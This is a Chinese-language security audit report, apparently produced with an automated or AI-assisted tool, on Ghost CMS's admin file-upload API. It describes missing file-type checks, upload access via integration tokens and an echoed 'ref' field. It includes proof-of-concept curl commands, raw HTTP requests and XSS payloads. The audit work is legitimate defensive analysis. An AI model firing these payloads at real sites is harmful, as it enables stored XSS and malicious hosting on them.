# 接口审计报告

## 1. 审计入口
- 审计函数：`api.files.upload`
- 路由/URL：`POST /ghost/api/admin/files/upload`
- 文件位置：
  - [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):318
  - [ghost/core/core/server/api/endpoints/files.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/files.js):5
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 文件上传 | `file` | multipart/form-data | 任意文件 | 是 | 路由未调用 `upload.validation({type:'files'})` |
| 文件名 | `frame.file.originalname` | 上传文件元数据 | string | 是 | 最终用于存储层命名 |
| 文件内容 | `frame.file.path` 指向的临时文件 | `/tmp` 中上传结果 | bytes | 是 | 最终复制到 files 存储 |
| 请求体 | `ref` | 输出序列化使用 | string | 是 | 回显到响应中的 `files[0].ref` |
| 认证上下文 | session / admin token | `mw.authAdminApi` | cookie / Authorization | 是 | `files POST` 在 integration token allowlist 中 |

## 3. 数据流分析

1. 路由定义在 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):318，链路为：
   - `mw.authAdminApi`
   - `apiMw.upload.single('file')`
   - `http(api.files.upload)`
2. 与 `images/upload`、`themes/upload` 不同，这里没有调用 `apiMw.upload.validation({type: 'files'})`，因此路由层没有扩展名与 MIME 白名单校验。
3. `apiMw.upload.single('file')` 在 [ghost/core/core/server/web/api/middleware/upload.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/middleware/upload.js):58 使用 `multer` 将文件先写到系统临时目录。
4. 进入控制器 [ghost/core/core/server/api/endpoints/files.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/files.js):5 后，`query(frame)` 调用 `storage.getStorage('files').save({name: frame.file.originalname, path: frame.file.path})`。
5. `files` 存储默认是 [ghost/core/core/server/adapters/storage/LocalFilesStorage.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/adapters/storage/LocalFilesStorage.js):13，继承自 `LocalStorageBase`。
6. `LocalStorageBase.save()` 在 [ghost/core/core/server/adapters/storage/LocalStorageBase.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/adapters/storage/LocalStorageBase.js):40：
   - 计算目标目录
   - 调用 `getUniqueFileName(file, targetDir)` 生成不冲突文件名
   - 将临时文件 `fs.copy()` 到 `content/files/...`
   - 生成 `/content/files/...` 对应 URL 返回
7. 输出序列化在 [ghost/core/core/server/api/endpoints/utils/serializers/output/files.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/serializers/output/files.js):17，返回：
   - `files[0].url`
   - `files[0].ref`（直接回显 `frame.data.ref`）
8. 输入校验层方面，虽然存在 [ghost/core/core/server/api/endpoints/utils/validators/input/files.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/validators/input/files.js):1 的 `upload()` 校验，但这里只检查 `limitService.errorIfIsOverLimit('uploads', {currentCount: frame.file.size})`，不做文件类型限制。

## 4. 漏洞列表

### 漏洞 1: 缺少文件类型白名单，存在任意文件上传到可静态访问目录
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  路由仅使用 `upload.single('file')`，没有调用 `upload.validation({type:'files'})`；输入 validator 也只检查大小，不检查扩展名与 MIME。结果是攻击者可以上传任意类型文件到 `content/files`，并获得一个可直接访问的静态 URL。
- 漏洞触发数据流：
  `POST /ghost/api/admin/files/upload` -> `multer` 接收任意文件 -> `api.files.upload` -> `LocalFilesStorage.save()` -> 文件写入 `content/files/...` -> 返回公开 URL。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/files/upload HTTP/1.1
  Host: target
  Content-Type: multipart/form-data; boundary=...

  --...
  Content-Disposition: form-data; name="file"; filename="poc.html"
  Content-Type: text/html

  <script>alert(document.domain)</script>
  --...
  ```
- 漏洞利用脚本或命令行：
  ```bash
  cat > /tmp/poc.html <<'EOF'
  <script>alert(document.domain)</script>
  EOF

  curl -s -X POST 'https://target/ghost/api/admin/files/upload' \
    -H 'Authorization: Ghost TOKEN' \
    -F 'file=@/tmp/poc.html;type=text/html'
  ```
  然后访问响应中的 `files[0].url`。
- 影响：
  可将任意 HTML、SVG、XML、JSON 或其他活跃内容落入站点同源的静态目录，可能形成存储型 XSS、钓鱼页托管、恶意内容分发或同源策略滥用。
- 利用前提：
  需要后台权限或 integration token。
- 现有防护：
  大小受 `limitService` 控制；文件名冲突会被重命名避免覆盖。
- 绕过/失败原因分析：
  不需要绕过。问题来自本身缺少类型校验。

### 漏洞 2: Integration token 允许任意文件上传，放大高危攻击面
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  `tokenPermissionCheck` allowlist 允许 `files: ['POST']`。结合上面的任意文件上传，泄露的 integration token 可被直接用来在站点同源目录中投递恶意文件。
- 漏洞触发数据流：
  `Authorization: Ghost <integration token>` -> `mw.authAdminApi` -> `tokenPermissionCheck` 命中 `files POST` -> `api.files.upload` -> `LocalFilesStorage.save()`。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/files/upload HTTP/1.1
  Host: target
  Authorization: Ghost <integration-token>
  Content-Type: multipart/form-data
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X POST 'https://target/ghost/api/admin/files/upload' \
    -H 'Authorization: Ghost INTEGRATION_TOKEN' \
    -F 'file=@/tmp/poc.html;type=text/html'
  ```
- 影响：
  一旦 integration token 泄露，攻击者无需后台 session 即可在同源路径下托管恶意内容。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  需要合法 token；无匿名访问。
- 绕过/失败原因分析：
  这是权限模型与路由校验共同导致的直接风险。

### 漏洞 3: `ref` 字段直接回显，存在下游反射型 XSS 待验证点
- 结论：待验证
- 漏洞等级：低
- 漏洞原理：
  输出序列化器会将 `frame.data.ref` 直接返回给客户端。若后台前端组件在后续 UI 中未安全编码该字段，可能形成反射型或 DOM 型 XSS。
- 漏洞触发数据流：
  `multipart/form-data` 中 `ref` -> `frame.data.ref` -> `serializers/output/files.js` -> JSON 响应。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/files/upload HTTP/1.1
  Host: target
  Content-Type: multipart/form-data
  [ref=<img src=x onerror=alert(1)>]
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X POST 'https://target/ghost/api/admin/files/upload' \
    -H 'Authorization: Ghost TOKEN' \
    -F 'ref=<img src=x onerror=alert(1)>' \
    -F 'file=@/tmp/poc.txt;type=text/plain'
  ```
- 影响：
  若前端未做转义，可能污染管理端显示。
- 利用前提：
  需要后续前端渲染链路存在未转义显示。
- 现有防护：
  当前仅在 API 层返回 JSON，没有直接 HTML 输出。
- 绕过/失败原因分析：
  需要结合前端消费代码验证。

## 5. 待验证点
- 需要实际验证站点是否允许上传 `.html`、`.svg`、`.xml` 等活跃内容并同源访问。
- 需要验证上传 URL 是否默认受 CSP、下载头或 MIME 嗅探控制影响。
- 需要结合管理端前端代码确认 `ref` 是否会被未转义地显示。

## 6. 结论
`POST /ghost/api/admin/files/upload` 是目前已审接口里最明确的高危点之一。核心问题不是复杂数据流，而是“应该存在的文件类型校验缺失了”，从而把这个接口变成了可静态访问目录中的任意文件上传入口。再叠加 integration token 允许调用，该风险优先级很高。
